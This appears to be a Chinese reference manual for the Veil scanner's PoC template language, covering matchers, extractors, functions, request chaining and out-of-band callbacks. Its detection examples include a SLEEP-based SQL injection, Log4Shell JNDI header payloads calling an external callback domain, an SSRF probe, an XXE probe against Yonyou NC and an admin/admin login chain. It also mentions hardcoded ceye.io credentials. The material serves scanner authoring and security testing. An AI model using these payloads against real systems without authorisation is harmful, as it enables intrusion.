#@ matcher: response_time > 5 && status_code == 200

# 精确到小数
#@ matcher: response_time >= 9.5
```

**完整示例 — SQL 盲注延迟检测：**

```poc
## id: sqli-time-blind-001
## name: SQL 时间盲注检测
## author: hack007x
## severity: high
## tags: sqli,blind,time-based

GET /api/user?id=1'%20AND%20SLEEP(10)--%20- HTTP/1.1
Host: {{Hostname}}
Accept: */*

#@ timeout: 30
#@ matcher: response_time > 10
#@ matcher: status_code == 200
```

#### `content_length` / `body_length`（响应体长度）

`content_length` 和 `body_length` 完全等效，返回响应 Body 的字节长度（`len(body)`，整数类型）。用于区分空页面与有效内容、检测信息泄露量等。

```poc
# 确保响应体非空
#@ matcher: content_length > 0

# 响应体超过一定大小（可能泄露了大量数据）
#@ matcher: body_length > 10240

# 配合状态码
#@ matcher: status_code == 200 && content_length > 100
```

#### `version_lt`、`version_gt`、`version_le`、`version_ge`、`version_eq`、`version_ne`（语义化版本比较）

专门用于版本号的语义化比较，确保 `1.10.0 > 1.9.0`（数字级别而非字典序）。

**比较规则：**

- 版本号按 `.` 和 `-` 分段，每段优先数字比较，非数字段走字典序
- 自动去除前导 `v` / `V`（如 `v2.1.0` → `2.1.0`）
- 缺失段视为 `0`：`2.0` == `2.0.0`
- 短版本 < 长版本（当额外段不全为零时）：`2.0` < `2.0.1`
- 预发布标签字典序比较：`1.0.0-alpha` < `1.0.0-beta` < `1.0.0-rc1`

| 运算符        | 含义              | 示例                                |
|-------------|-----------------|-------------------------------------|
| `version_lt`| 版本小于          | `version version_lt "1.1.8"`       |
| `version_gt`| 版本大于          | `version version_gt "2.0.0"`       |
| `version_le`| 版本小于等于       | `version version_le "3.0.0"`       |
| `version_ge`| 版本大于等于       | `version version_ge "1.0.0"`       |
| `version_eq`| 版本精确相等       | `version version_eq "1.2.3"`       |
| `version_ne`| 版本不等于         | `version version_ne "1.0.0"`       |

> **左值来源：** 版本号通常通过提取器（`#> extract:`）从响应中提取后，以提取器变量名作为左值。

**完整示例 — 版本范围漏洞检测：**

```poc
## id: nginx-vuln-version-001
## name: Nginx 版本漏洞范围检测
## author: hack007x
## severity: medium
## tags: nginx,version

GET / HTTP/1.1
Host: {{Hostname}}

#> extract: name=nginx_ver, from=headers, regex=/nginx\/([0-9]+\.[0-9]+\.[0-9]+)/, group=1

#@ condition: and
#@ matcher: status_code == 200
#@ matcher: nginx_ver version_ge "1.0.0"
#@ matcher: nginx_ver version_lt "1.25.4"
```

> 上面的 PoC 先从 `Server` 头中用正则提取 Nginx 版本号到 `nginx_ver` 变量，然后在 matcher 中用 `version_ge` 和 `version_lt` 判断是否在受影响的版本区间内（`>= 1.0.0` 且 `< 1.25.4`）。

#### 提取器变量作为左值

在同一请求或前序请求中通过 `#> extract:` 提取到的变量，可以直接在 `#@ matcher:` 中作为左值使用。匹配器执行时，会先查找内置左值（`status_code`、`body` 等），未匹配时从已提取的变量表中查找。

```poc
# 先提取版本号，再用版本比较判断
#> extract: name=app_version, from=body, json=$.version
#@ matcher: app_version version_lt "2.0.0"

# 提取某个字段值，用字符串运算符判断
#> extract: name=role, from=body, json=$.data.role
#@ matcher: role == "admin"

# 提取数字字符串，配合 contains / matches 使用
#> extract: name=db_type, from=body, kval=database
#@ matcher: db_type contains "mysql"
```

**完整示例 — 提取版本 + 版本比较二合一：**

```poc
## id: jquery-outdated-001
## name: jQuery 过时版本检测
## author: hack007x
## severity: low
## tags: jquery,version,frontend

GET / HTTP/1.1
Host: {{Hostname}}

#> extract: name=jq_ver, from=body, regex=/jquery[\/\-]?v?([0-9]+\.[0-9]+\.[0-9]+)/, group=1

#@ matcher: status_code == 200
#@ matcher: jq_ver version_lt "3.5.0"
```

#### `contains`（包含）

- 检查左值字符串**是否包含**右值子串
- **不区分大小写**（内部实现：`strings.Contains(strings.ToLower(lhs), strings.ToLower(rhs))`）
- 右值必须加引号（单引号或双引号均可）

```poc
#@ matcher: body contains "root:x:0:0"
#@ matcher: body contains "Exception"
#@ matcher: url contains "/admin"
#@ matcher: header["content-type"] contains "application/json"
```

#### `not_contains`（不包含）

- 检查左值字符串**是否不包含**右值子串
- **不区分大小写**

```poc
#@ matcher: body not_contains "Access Denied"
#@ matcher: body not_contains "403 Forbidden"
```

#### `matches`（正则匹配）

- 使用 Go 标准库 `regexp` 进行正则匹配
- 自动在模式前添加 `(?is)` 标志：
  - `i`：**忽略大小写**
  - `s`：**点号 `.` 匹配换行符**
- 正则写法：用 `/pattern/` 包裹（斜杠仅作为定界符，不是正则的一部分）
- 也可以直接写未加斜杠的 pattern（但不推荐）

```poc
#@ matcher: body matches /root:\w+:\d+:\d+/
#@ matcher: body matches /\{"token":"[a-f0-9]{32}"\}/
#@ matcher: body matches /error|exception|warning/
#@ matcher: url matches /\/api\/v[0-9]+\//
```

#### `starts_with`（以…开头）

- 检查左值字符串是否以右值开头
- **区分大小写**
- 右值必须加引号

```poc
#@ matcher: body starts_with "{"
#@ matcher: body starts_with "<?xml"
#@ matcher: url starts_with "https://"
```

#### `ends_with`（以…结尾）

- 检查左值字符串是否以右值结尾
- **区分大小写**
- 右值必须加引号

```poc
#@ matcher: body ends_with "}"
#@ matcher: url ends_with ".php"
```

#### `not` / `!`（非，前缀写法）

```poc
#@ matcher: not body contains "permission denied"
#@ matcher: !body contains "login required"
#@ matcher: not (status_code == 200 && body contains "ok")
```

> `not ` 和 `!` 完全等效，后面可以跟任意复杂表达式（包括带括号的复合表达式）。
> `!` 后面紧跟 `=` 时（即 `!=`）不会被当作 NOT 前缀。

#### 字符串右值的转义序列

当右值用引号包裹时，**仅**支持以下三种转义：

| 写法   | 含义       |
|------|----------|
| `\n` | 换行符     |
| `\t` | Tab 键    |
| `\r` | 回车符     |

> ⚠️ **重要限制：不支持 `\"` 转义！** 引号字符串内的 `\"` **不会**被反转义为双引号 `"`，而是会按字面值 `\"` 进行比较。这意味着如果需要匹配包含双引号 `"` 的内容，**不能**使用 `contains` + `\"` 的方式。

**错误写法（无法匹配）：**

```poc
# ❌ 错误！ \"id 不会被解析为 "id，实际比较的是字面字符串 \"id（含反斜杠）
#@ matcher: body contains "[{\"id"
```

**正确的替代方案：**

1. **使用 `matches` + 正则表达式**（推荐）：正则中 `"` 不需要转义，直接写即可
```poc
# ✅ 正确！正则中 " 无需转义
#@ matcher: body matches /\[\{"id.*"name":/
```

2. **使用单引号包裹**：单引号内可以自由使用双引号字符
```poc
# ✅ 正确！单引号内双引号不需要转义
#@ matcher: body contains '{"id'
```

3. **拆分为不含引号的子串匹配**：避开引号字符
```poc
# ✅ 正确！拆成两部分，避免引号
#@ matcher: body contains "[{" && body contains "name"
```

```poc
#@ matcher: body contains "line1\nline2"
```

### 6.5 多条 Matcher 与 condition

当一个请求块有多条 `#@ matcher:` 时，由 `#@ condition:` 控制它们的组合方式。

| condition 值 | 语义                                              |
|------------|--------------------------------------------------|
| `and`（默认）| 所有 matcher 全部为 true，才认为该请求通过         |
| `or`       | 任意一个 matcher 为 true，就认为该请求通过         |

```poc
# AND 示例：必须同时满足状态码 200 且 body 包含关键词
#@ condition: and
#@ matcher: status_code == 200
#@ matcher: body contains "admin_panel"

# OR 示例：检测多种 SQL 错误关键词，任意一个即可
#@ condition: or
#@ matcher: body contains "SQL syntax"
#@ matcher: body contains "ORA-01756"
#@ matcher: body contains "mysql_fetch"
```

> **重要区分：**
> - `#@ condition:` 控制的是**多条 matcher 行之间**的关系
> - 单条 matcher 内部也可以用 `&&` / `||` 组合复杂逻辑

---

## 7. 提取器（Extractor）完整参考

格式：`#> extract: key=value, key=value, ...`

提取器从 HTTP 响应中抓取一个值，存入指定变量名，供**后续请求块**通过 `{{变量名}}` 引用。

### 7.1 提取来源（from）完整列表

| `from` 值                    | 说明                                                 |
|----------------------------|------------------------------------------------------|
| `body`（默认，空时也是 body） | 完整响应体文本                                        |
| `url`                      | 最终响应的 URL（跟随重定向后的实际地址）                |
| `status_code`              | HTTP 状态码（以**字符串**形式返回，如 `"200"`）        |
| `status`                   | 同 `status_code`，完全等效                            |
| `header` / `headers`       | 所有响应头拼接成的字符串，格式为 `key: value\n` 逐行  |
| `header["Header-Name"]`    | 指定响应头的值，Header 名不区分大小写                 |
| `header['Header-Name']`    | 同上，支持单引号                                      |
| `headers["Header-Name"]`   | 同上，`header` 和 `headers` 等效                     |
| `headers.header-name`      | 点号语法，Header 名转为小写后查找                     |
| `header.header-name`       | 同上                                                  |

> 如果 `from` 指定的值无法识别，默认退回到 `body`。

### 7.2 提取方法完整列表

| 方法关键字 | 参数写法         | 说明                              |
|-----------|----------------|----------------------------------|
| `regex`   | `regex=/pattern/` | 正则表达式提取，自动加 `(?is)` 标志 |
| `json`    | `json=$.path`  | JSON 路径提取                     |
| `kval`    | `kval=key`     | Key=Value 格式提取                |
| `xpath`   | `xpath=//path` | XPath 提取（当前为**空实现**，始终返回空字符串）|

**方法选择优先级（从 parser.go 的 switch-case 顺序）：** `regex` > `json` > `xpath` > `kval`。若同时写了多个方法关键字，只有按此优先级排在最前的会生效。

### 7.3 提取器参数完整列表

| 参数名       | 是否必填 | 默认值    | 说明                                              |
|------------|--------|---------|--------------------------------------------------|
| `name`     | ✅ 必填  | —       | 变量名，用于后续 `{{变量名}}` 引用；必须是合法标识符 |
| `from`     | 否      | `body`  | 提取来源（见 7.1）                                |
| `regex`    | 见说明  | —       | 正则表达式（四种方法之一）                         |
| `json`     | 见说明  | —       | JSON 路径（四种方法之一）                          |
| `xpath`    | 见说明  | —       | XPath 表达式（空实现）                            |
| `kval`     | 见说明  | —       | Key 名称（四种方法之一）                          |
| `group`    | 否      | `1`     | 正则捕获组编号，`0`=整个匹配，`1`=第一捕获组       |
| `internal` | 否      | `false` | 设为 `true` 或 `1` 时，该变量不输出到报告          |

**KV 解析器（parseKV）的值格式支持：**

| 值格式               | 示例                            | 说明                        |
|---------------------|--------------------------------|----------------------------|
| `/pattern/`         | `regex=/root:(\w+)/`           | 正则模式（斜杠定界）         |
| `"quoted"`          | `name="csrf_token"`            | 双引号包裹                   |
| `'quoted'`          | `name='csrf_token'`            | 单引号包裹                   |
| `plain`             | `name=token`                   | 无引号（读到逗号为止）       |

> 正则和引号内的反斜杠 `\` 会被作为转义字符处理（`\\` → 字面 `\`）。

### 7.4 各方法详解

#### `regex`（正则提取）

- 正则写在两端斜杠之间：`regex=/pattern/`
- 自动加 `(?is)` 标志（忽略大小写，点号匹配换行）
- `group` 参数控制返回哪个捕获组：
  - `group=0`：返回**整个匹配**
  - `group=1`（默认）：返回**第一个捕获组** `(...)` 的内容
  - `group=2`：第二个捕获组，以此类推
- 若 group 超出实际捕获组数量，返回整个匹配（`m[0]`）

```poc
#> extract: name=csrf, from=body, regex=/name="csrf_token" value="([^"]+)"/, group=1
#> extract: name=version_line, from=body, regex=/Apache\/[\d.]+/, group=0
#> extract: name=user_id, from=body, regex=/("id"\s*:\s*(\d+))/, group=2
#> extract: name=redirect_url, from=header["location"], regex=/(.+)/, group=1
```

#### `json`（JSON 路径提取）

- 路径格式：`$.field.subfield` 或 `.field.subfield` 或 `field.subfield`
- 前缀 `$` 和开头的 `.` 会被自动去掉
- 路径按 `.` 分割为段（segment），逐级深入 JSON 结构
- 支持数组下标：用数字作为路径段，如 `$.users.0.name` 表示 `users[0].name`
- JSON key 匹配是**区分大小写**的（直接使用原始 key）
- 若路径不存在或类型不匹配，返回空字符串
- 返回值通过 `fmt.Sprintf("%v", value)` 转为字符串
- `nil` 值返回空字符串

```poc
#> extract: name=token, from=body, json=$.data.access_token
#> extract: name=first_user, from=body, json=$.users.0.email
#> extract: name=status, from=body, json=code
#> extract: name=total, from=body, json=$.pagination.total
```

#### `kval`（Key=Value 提取）

- 提取文本中 `key=value` 或 `key: value` 格式的值
- 使用的正则模式：`(?i)KEY\s*[=:]\s*([^\s,;&'"<>]+)`
- Key 匹配**不区分大小写**
- 提取内容到第一个空白字符、`,`、`;`、`&`、`'`、`"`、`<`、`>` 为止

```poc
#> extract: name=session, from=body, kval=PHPSESSID
#> extract: name=server_info, from=headers, kval=Server
#> extract: name=db_host, from=body, kval=database_host
```

#### `xpath`（XPath 提取，空实现）

> ⚠️ **当前版本 XPath 提取器是空实现，永远返回空字符串。** 语法可以通过验证，但运行时不会提取到任何值。需集成 `antchfx/xpath` 或 `golang.org/x/net/html` 库才能生效。

```poc
#> extract: name=title, from=body, xpath=//title/text()
```

#### `internal`（内部变量）

将 `internal=true` 或 `internal=1` 标记的变量**不会出现在扫描报告和终端输出中**，但仍然可以在后续请求中通过 `{{变量名}}` 引用。适合用于中间步骤（如认证 Token）。

```poc
#> extract: name=auth_token, from=body, json=$.token, internal=true
```

---

## 8. 占位符与模板引擎

格式：`{{表达式}}`

占位符可以出现在：请求路径、请求头（键名和值）、请求体。
**不能**出现在匹配器表达式内部（匹配器对纯文本操作，占位符不做二次解析）。

**解析引擎求值顺序：**

1. 判断是否是函数调用（`name(args)` 格式）→ 调用对应函数
2. 查动态内置变量（`random_ua`、`timestamp`）
3. 查存储变量（先区分大小写精确匹配，再不区分大小写回退匹配）
4. 以上都不匹配 → 保持原样 `{{表达式}}`（不替换）

### 8.1 内置变量完整列表

以下变量由 Veil 在扫描时根据**目标 URL** 自动生成，无需 `#$` 定义。

| 变量名           | 说明                                                | 示例（目标：`https://example.com:8080/app`）|
|----------------|---------------------------------------------------|------------------------------------------|
| `{{Hostname}}`  | 仅主机名，不含端口                                  | `example.com`                            |
| `{{Host}}`      | 主机名:端口                                         | `example.com:8080`                       |
| `{{BaseURL}}`   | `scheme://host:port`                              | `https://example.com:8080`               |
| `{{RootURL}}`   | 同 `BaseURL`，完全等效                             | `https://example.com:8080`               |
| `{{Scheme}}`    | 协议部分                                           | `https`                                  |
| `{{Port}}`      | 端口号字符串（若 URL 未写端口，https 默认 443，http 默认 80）| `8080`                          |
| `{{Path}}`      | URL 路径部分（若无路径，值为 `/`）                  | `/app`                                   |
| `{{random_ua}}` | 每次调用随机返回 5 个 UA 字符串中的一个              | 见下方                                    |
| `{{timestamp}}` | 当前 Unix 时间戳（十进制整数字符串）                | `1711900000`                             |
| `{{oob_domain}}`| OOB 回调域名，由 OOB 管理器自动生成（无需任何参数）  | `abc123.kvdu84.ceye.io`                  |
| `{{oob_host}}`  | 同 `oob_domain`，完全等效                          | `abc123.kvdu84.ceye.io`                  |
| `{{oob_url}}`   | `http://{{oob_domain}}`                           | `http://abc123.kvdu84.ceye.io`           |

**`{{random_ua}}` 包含的 UA 字符串（5 个）：**

- Chrome on Windows 10 (122.0)
- Chrome on macOS 10.15.7 (122.0)
- Chrome on Linux x86_64 (122.0)
- Firefox on Windows 10 (123.0)
- Firefox on macOS 14.3 (123.0)

### 8.2 内置函数完整列表

| 函数名             | 最少参数 | 最多参数 | 说明                                   |
|------------------|---------|---------|--------------------------------------|
| `base64`         | 1       | 1       | Base64 标准编码（含 `=` 填充）         |
| `base64_decode`  | 1       | 1       | Base64 解码（自动尝试有无填充）        |
| `url_encode`     | 1       | 1       | URL 编码（空格变 `+`）                 |
| `url_decode`     | 1       | 1       | URL 解码                              |
| `md5`            | 1       | 1       | MD5 哈希，32 位小写十六进制            |
| `sha1`           | 1       | 1       | SHA-1 哈希，40 位小写十六进制          |
| `sha256`         | 1       | 1       | SHA-256 哈希，64 位小写十六进制        |
| `hex_encode`     | 1       | 1       | 十六进制编码                          |
| `hex_decode`     | 1       | 1       | 十六进制解码                          |
| `to_lower`       | 1       | 1       | 字符串转小写                          |
| `to_upper`       | 1       | 1       | 字符串转大写                          |
| `trim`           | 1       | 1       | 去除首尾空白字符                      |
| `len`            | 1       | 1       | 返回字符串**字节长度**                 |
| `reverse`        | 1       | 1       | 按 Unicode rune 反转                  |
| `replace`        | 3       | 3       | 替换所有出现的子串                    |
| `concat`         | 1       | 不限    | 拼接所有参数                          |
| `random_str`     | 0       | 1       | 随机小写字母字符串                    |
| `random_int`     | 0       | 2       | 随机整数                              |

### 8.3 每个函数详解

#### `base64(x)` — Base64 编码

使用 Go 的 `base64.StdEncoding`（含 `=` 填充的标准编码）。

```poc
#$ auth = {{base64(admin:password123)}}
# 结果：YWRtaW46cGFzc3dvcmQxMjM=

GET /protected HTTP/1.1
Authorization: Basic {{base64({{user}}:{{pass}})}}
```

#### `base64_decode(x)` — Base64 解码

先尝试标准解码（自动补 `==` 填充），失败则尝试 RawStdEncoding（无填充）。两种都失败返回空字符串。

```poc
#$ decoded = {{base64_decode(YWRtaW46cGFzc3dvcmQ=)}}
# 结果：admin:password
```

#### `url_encode(x)` — URL 编码

使用 `url.QueryEscape`：空格变 `+`，特殊字符变 `%XX`。

```poc
GET /search?q={{url_encode(hello world & more)}} HTTP/1.1
# 路径变为：/search?q=hello+world+%26+more
```

#### `url_decode(x)` — URL 解码

使用 `url.QueryUnescape`。解码失败时返回空字符串。

```poc
#$ raw = {{url_decode(hello%20world%3D1)}}
# 结果：hello world=1
```

#### `md5(x)` — MD5 哈希

```poc
#$ hash = {{md5(password)}}
# 结果：5f4dcc3b5aa765d61d8327deb882cf99
```

#### `sha1(x)` — SHA-1 哈希

```poc
#$ h = {{sha1(password)}}
# 结果：5baa61e4c9b93f3f0682250b6cf8331b7ee68fd8
```

#### `sha256(x)` — SHA-256 哈希

```poc
#$ h = {{sha256(password)}}
# 结果：5e884898da28047151d0e56f8dc6292773603d0d6aabbdd62a11ef721d1542d8
```

#### `hex_encode(x)` — 十六进制编码

```poc
#$ hex = {{hex_encode(ABC)}}
# 结果：414243
```

#### `hex_decode(x)` — 十六进制解码

十六进制字符串解码为 UTF-8。无效的十六进制输入返回空字符串。

```poc
#$ str = {{hex_decode(48656c6c6f)}}
# 结果：Hello
```

#### `to_lower(x)` — 转小写

```poc
#$ low = {{to_lower(ADMIN)}}
# 结果：admin
```

#### `to_upper(x)` — 转大写

```poc
#$ up = {{to_upper(admin)}}
# 结果：ADMIN
```

#### `trim(x)` — 去除首尾空白

去除首尾所有 Unicode 空白字符（空格、Tab、换行等）。

```poc
#$ clean = {{trim(  hello world  )}}
# 结果：hello world
```

#### `len(x)` — 字节长度

返回字符串的**字节数**（不是 Unicode 字符数，中文等多字节字符每个字符计多个字节）。

```poc
#$ n = {{len(hello)}}
# 结果：5
```

#### `reverse(x)` — 反转字符串

按 **Unicode rune** 反转，正确处理多字节字符。

```poc
#$ rev = {{reverse(hello)}}
# 结果：olleh
```

#### `replace(x, old, new)` — 替换所有

替换字符串 `x` 中**所有**出现的 `old` 为 `new`（使用 `strings.ReplaceAll`）。恰好需要 3 个参数。

```poc
#$ result = {{replace(hello world world, world, veil)}}
# 结果：hello veil veil
```

#### `concat(a, b, ...)` — 字符串拼接

将所有参数直接拼接，无分隔符。至少 1 个参数，最多不限。

```poc
#$ full_url = {{concat({{Scheme}}://, {{Hostname}}, /api/v1)}}
# 结果：https://example.com/api/v1
```

#### `random_str(n)` — 随机小写字母字符串

- 参数 `n`：长度（整数），可省略，默认为 `8`
- 字符集：`abcdefghijklmnopqrstuvwxyz`（26 个小写字母）
- 每次调用结果不同

```poc
#$ marker = {{random_str(16)}}
GET / HTTP/1.1
X-Trace-Id: {{random_str()}}
```

#### `random_int(min, max)` — 随机整数

- 参数：`min, max`，两个整数，可省略，默认范围 `[0, 65535)`
- 返回范围：`[min, max)`（包含 min，不包含 max）
- 若 `max <= min`，直接返回 `min`

```poc
#$ port = {{random_int(10000, 60000)}}
X-Random-Port: {{random_int(1024, 65535)}}
```

**函数参数的解析规则：**

- 参数用逗号 `,` 分隔
- 参数可以用引号包裹（引号会被剥除）
- 不加引号的参数如果是已定义的变量名，会自动解析为变量的值
- 参数中可以包含 `{{...}}` 占位符（会被递归解析）

### 8.4 嵌套与迭代解析规则

- 占位符支持**嵌套**：`{{base64({{payload}})}}`
- 解析器对整个字符串最多执行 **8 轮**迭代替换，直到没有新的替换发生为止
- 每轮只替换**最内层**（不含花括号嵌套）的 `{{...}}`，从内向外逐层展开
- 正则匹配：`\{\{[^{}]+\}\}`（不匹配含有花括号的内容，因此外层等内层解析完后下一轮才能匹配）

```poc
#$ payload = SELECT 1
#$ encoded = {{base64({{url_encode({{payload}})}})}}
# 第1轮：{{payload}} → SELECT 1
# 第2轮：{{url_encode(SELECT 1)}} → SELECT+1
# 第3轮：{{base64(SELECT+1)}} → U0VMRUNUKzE=
```

---

## 9. 多请求链式 PoC

使用 `---`（独占一行，允许前后有空白字符）分隔多个请求块。

### 9.1 链式执行规则（默认模式）

- 请求块按顺序执行（按 `Index` 递增：0, 1, 2, ...）
- 第 N 个请求块的**提取器**提取到的变量，从第 N+1 个请求块起可用
- 每个请求块内的 matcher 都必须通过，才继续执行下一块
- **任意一个**请求块的 matcher 不通过，立即终止，不报告漏洞
- **任意一个**请求块发生网络错误（超时、连接失败等），立即终止
- 所有请求块的 matcher 全部通过，才最终判定为漏洞存在
- 最终结果的 `MatchedAt` 是最后一个请求的 `FinalURL`
- **多值变量在链式请求中的行为**：每次迭代执行完整的请求链，而不是只重试单个请求

### 9.2 首匹配停止模式（stop_scan）

在文件中添加 `#@ stop_scan: true`（只需写一次），即可切换为**首匹配停止**模式：

- 请求块仍然按顺序执行
- **任一请求块**的 matcher 全部通过 → 立即判定漏洞存在，**跳过所有剩余请求块**
- 某个请求块 matcher 不通过 → **不终止**，继续尝试下一个请求块
- 网络错误的请求块视为不匹配，继续尝试下一个
- 所有请求块都不匹配 → 判定无漏洞
- 最终结果的 `MatchedAt` 是**第一个匹配成功的请求**的 `FinalURL`

**对比：**

| 行为               | 默认模式                      | `stop_scan: true`              |
|-------------------|------------------------------|-------------------------------|
| 多请求块关系       | 逻辑与（全部通过才算漏洞）     | 逻辑或（任一通过即算漏洞）      |
| 某块不匹配         | 立即终止，判定无漏洞           | 继续尝试下一块                 |
| 结果 MatchedAt    | 最后一个请求的 URL             | 第一个匹配成功的请求 URL        |
| 典型场景           | 链式利用（登录→提权→读文件）   | 多路径探测（路径A/路径B/路径C）  |

**完整示例：**
```poc
## id: VEID-2024-0102
## name: 用友 NC HRSS XXE 文件读取
## author: hack007x
## severity: high
## tags: xxe,yongyou,nc


#@ stop_scan: true

POST /hrss/dorado/smartweb2.RPC.d?__rpc=true HTTP/1.1
Host: {{Hostname}}
User-Agent: {{random_ua}}
Content-Type: application/x-www-form-urlencoded

test123

#@ matcher: header["Content-Type"] contains "xml"

---

POST /hrss/dorado/smartweb2.RPC.d?__rpc=true HTTP/1.1
Host: {{Hostname}}
User-Agent: {{random_ua}}
Content-Type: application/x-www-form-urlencoded

test

#@ matcher: header["Content-Type"] contains "html"
```
> 第一个请求匹配成功（返回 XML）→ 立刻报漏洞，第二个请求不再发送。
> 第一个不匹配 → 继续尝试第二个请求。两个都不匹配 → 判定无漏洞。

```poc
## id: auth-bypass-001
## name: 两步认证绕过
## author: hack007x
## severity: high

# ── 请求 1：获取登录页面，提取 CSRF Token ──────────────

GET /login HTTP/1.1
Host: {{Hostname}}

#@ matcher: status_code == 200
#@ matcher: body contains "_token"
#> extract: name=csrf_token, from=body, regex=/name="_token" value="([^"]+)"/, internal=true

---

# ── 请求 2：使用 CSRF Token 登录 ──────────────────────

POST /login HTTP/1.1
Host: {{Hostname}}
Content-Type: application/x-www-form-urlencoded

_token={{csrf_token}}&username=admin&password=admin

#@ matcher: status_code == 302
#@ matcher: header["location"] contains "/dashboard"
```

---

## 10. OOB 带外回调系统

OOB（Out-of-Band，带外）是通过第三方 DNS/HTTP 回调服务，验证目标是否真正触发了注入的技术手段（如 Log4Shell JNDI、SSRF、XXE 等）。

### 10.1 工作原理

```
1. veil 启动时自动初始化 OOB 管理器（无需任何参数）
2. 若模板需要 OOB，管理器为每次扫描生成唯一 token（12 位随机字母数字）
3. 注入域名格式：<token>.<provider_base_domain>
   e.g.  abc123xyz789.kvdu84.ceye.io
4. 发送请求后等待 8 秒，再每 5 秒轮询一次，最多轮询 12 次（总等待约 68 秒）
5. Provider API 返回命中记录 → oob_received = true
6. 超时无回调 → oob_received = false
```

### 10.2 Provider 优先级与自动选择

OOB 管理器按以下顺序尝试连接，使用第一个成功的 Provider：

| 优先级 | Provider             | 类型           | 说明                                      |
|-------|----------------------|----------------|------------------------------------------|
| 1     | **ceye.io**          | DNS + HTTP     | 内置硬编码凭据，最稳定（需要网络可达 api.ceye.io） |
| 2     | **interactsh**       | DNS + HTTP + SMTP | 公共实例 `oast.pro`，无需注册             |
| 3     | **dnslog.cn**        | DNS            | 中国大陆备用，稳定性一般                   |
| 4     | **dig.pm**           | DNS            | 最终备用                                  |

> **ceye.io 凭据已内置**：domain `kvdu84.ceye.io`，token 硬编码在 `oob.go` 中。  
> 如需更换凭据，修改 `oob.go` 顶部的 `ceyeDomain` 和 `ceyeToken` 常量后重新编译。  
> 无需 `oob.yaml` 配置文件，启动时也不再读取该文件。

### 10.3 OOB 自动检测逻辑

Runner 会**自动检测**模板是否需要 OOB，无需手动设置任何标志。检测条件（满足任一即触发）：

- 某个请求块设置了 `#@ oob: dns` 或 `#@ oob: http`
- 某个请求块的 matcher 中含有 `oob_received`
- 请求路径、Body、Header 值中含有 `{{oob_domain}}`、`{{oob_url}}` 或 `{{oob_host}}`
- 任意 `#$` 变量的值中含有上述三个占位符

### 10.4 在 PoC 中使用 OOB

**基本步骤：**

1. 在请求路径/头/体中注入 `{{oob_domain}}` 或 `{{oob_url}}`
2. 添加 `#@ oob: dns`（或 `http`）声明期望的回调类型
3. 添加 `#@ matcher: oob_received == true` 作为判定条件

```poc
GET / HTTP/1.1
Host: {{Hostname}}
User-Agent: ${jndi:ldap://{{oob_domain}}/test}

#@ oob: dns
#@ matcher: oob_received == true
```

**`#@ oob:` 的合法值：**

| 值      | 触发场景                                    |
|--------|---------------------------------------------|
| `dns`  | 目标会发出 DNS 查询（Log4Shell、XXE 等）     |
| `http` | 目标会发出 HTTP 请求（SSRF、curl 注入等）    |

> **ceye.io 查询说明：** 管理器同时查询 ceye.io 的 `dns` 和 `http`（即 `request`）两种记录类型，  
> 因此无论是 DNS 回调还是 HTTP 回调，`#@ oob: dns` 和 `#@ oob: http` 都能检测到。  
> `oob` 指令主要用于文档说明和 validator 一致性检查，不影响实际轮询逻辑。

### 10.5 OOB 占位符说明

| 占位符            | 说明                                          | 示例值                           |
|-----------------|----------------------------------------------|---------------------------------|
| `{{oob_domain}}` | 完整的 OOB 回调域名（token + base domain）     | `abc123xyz789.kvdu84.ceye.io`  |
| `{{oob_host}}`   | 同 `{{oob_domain}}`，完全等效                 | `abc123xyz789.kvdu84.ceye.io`  |
| `{{oob_url}}`    | `http://{{oob_domain}}`（HTTP SSRF 场景用）   | `http://abc123xyz789.kvdu84.ceye.io` |

> OOB 域名只有在模板被检测到需要 OOB 且 OOB 管理器初始化成功后才会被填充。  
> 若 OOB 管理器不可用（所有 Provider 均无法连接），`{{oob_domain}}` 会保持原样不被替换。

### 10.6 OOB 轮询参数（内置，不可在 PoC 中修改）

| 参数         | 值      | 说明                              |
|------------|---------|----------------------------------|
| 初始等待    | 8 秒    | 等待目标服务器完成异步操作          |
| 轮询间隔    | 5 秒    | 每次查询之间的等待时间              |
| 最大轮询次数 | 12 次   | 超过则判定为未收到回调              |
| 总等待上限  | ~68 秒  | 8 + 12×5 = 68 秒                 |

> 使用 OOB 检测时，建议将请求块的 `#@ timeout:` 设置得足够大（如 `30`），  
> 避免 HTTP 请求超时后 runner 直接退出而跳过 OOB 轮询。

### 10.7 完整 OOB 示例

#### Log4Shell DNS 回调检测

```poc
## id: CVE-2021-44228
## name: Log4Shell JNDI 注入 (CVE-2021-44228)
## author: hack007x
## severity: critical
## cve: CVE-2021-44228
## tags: log4j,rce,oob,java,jndi
## description: Apache Log4j2 JNDI 注入，通过 OOB DNS 回调验证漏洞存在
## affects: Apache Log4j 2.0-beta9 to 2.14.1
## cvss-score: 10.0
## verification: true

GET / HTTP/1.1
Host: {{Hostname}}
User-Agent: ${jndi:ldap://{{oob_domain}}/ua}
X-Forwarded-For: ${jndi:ldap://{{oob_domain}}/xff}
X-Api-Version: ${jndi:ldap://{{oob_domain}}/xav}
Referer: ${jndi:ldap://{{oob_domain}}/ref}

#@ oob: dns
#@ timeout: 30
#@ matcher: oob_received == true
```

#### SSRF HTTP 回调检测

```poc
## id: ssrf-detect-001
## name: SSRF 带外 HTTP 回调检测
## author: hack007x
## severity: high
## tags: ssrf,oob

POST /api/fetch HTTP/1.1
Host: {{Hostname}}
Content-Type: application/json

{"url":"{{oob_url}}/ssrf-test"}

#@ oob: http
#@ timeout: 30
#@ matcher: oob_received == true
```

---

## 11. 注释规则

| 写法               | 效果                         |
|------------------|------------------------------|
| `# 任意文字`       | 整行被忽略，不影响任何逻辑    |
| `#`（单独一行）    | 空注释行，被忽略              |

**以下前缀不是注释，有特殊含义：**

| 前缀   | 含义     |
|------|--------|
| `## ` | 元数据   |
| `#$ ` | 变量定义  |
| `#@ ` | 指令/匹配器 |
| `#> ` | 提取器   |

**判定逻辑（源码）：** 一行以 `#` 开头，且第二个字符不是 `#`、`@`、`$`、`>` 时，视为注释。

---

## 12. 解析器行为与边界规则

### 前缀必须有空格

| ❌ 错误写法        | 被解析为 | ✅ 正确写法        |
|-----------------|---------|-----------------| 
| `##name: foo`   | 静默丢弃 | `## name: foo`  |
| `#@matcher: x`  | 静默丢弃 | `#@ matcher: x` |
| `#>extract: x`  | 静默丢弃 | `#> extract: x` |
| `#$var = x`     | 静默丢弃 | `#$ var = x`    |

### 指令出现位置

| 指令类型     | 必须在请求行之后才生效 | 写在请求行之前的结果 |
|------------|----------------------|------------------| 
| `#@ matcher:`    | ✅ 是              | **静默丢弃**       |
| `#> extract:`    | ✅ 是              | **静默丢弃**       |
 `#@ stop_scan:` / `attack:` | ❌ 否（模板级指令） | **正常生效** |
